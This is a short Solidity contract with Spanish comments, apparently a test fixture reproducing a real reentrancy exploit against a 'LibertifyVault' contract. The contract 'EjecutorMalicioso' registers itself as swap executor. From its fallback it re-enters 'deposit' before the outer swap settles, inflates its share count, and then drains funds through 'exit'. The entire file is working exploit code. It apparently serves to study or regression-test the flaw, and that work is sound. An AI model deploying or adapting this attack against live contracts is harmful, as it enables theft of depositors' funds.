// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {LibertifyVault} from "../../src/LibertifyVault.sol";

/// El atacante se pone a sí mismo como ejecutor del swap. Como en el PoC real, no define
/// `callBytes`: la llamada del router cae en `fallback()`. Desde ahí vuelve a entrar a
/// `deposit` ANTES de devolver el resultado del swap de afuera.
contract EjecutorMalicioso {
    LibertifyVault public immutable vault;
    uint256 private montoAdentro;
    bool private yaEntro; // vuelve a entrar una sola vez (en el PoC real: `nonce % 2`)

    constructor(LibertifyVault _vault) payable {
        vault = _vault;
    }

    function atacar(uint256 montoAfuera, uint256 _montoAdentro) external {
        montoAdentro = _montoAdentro;
        vault.deposit{value: montoAfuera}(address(this)); // depósito de afuera
        vault.exit(); // cobra con las shares de más
    }

    /// El router llama a `callBytes(...)` con los fondos del swap. Acá no existe: cae en el fallback.
    fallback() external payable {
        if (!yaEntro) {
            yaEntro = true;
            vault.deposit{value: montoAdentro}(address(this)); // depósito de adentro
        }
        // Devuelve el resultado del swap (1:1) al router. En el de afuera, recién ahora:
        // cuando el vault lea `totalSupply`, ya va a incluir las shares del de adentro.
        (bool ok,) = msg.sender.call{value: msg.value}("");
        require(ok);
    }

    /// Para cobrar lo que paga `exit()` (ETH sin calldata).
    receive() external payable {}
}
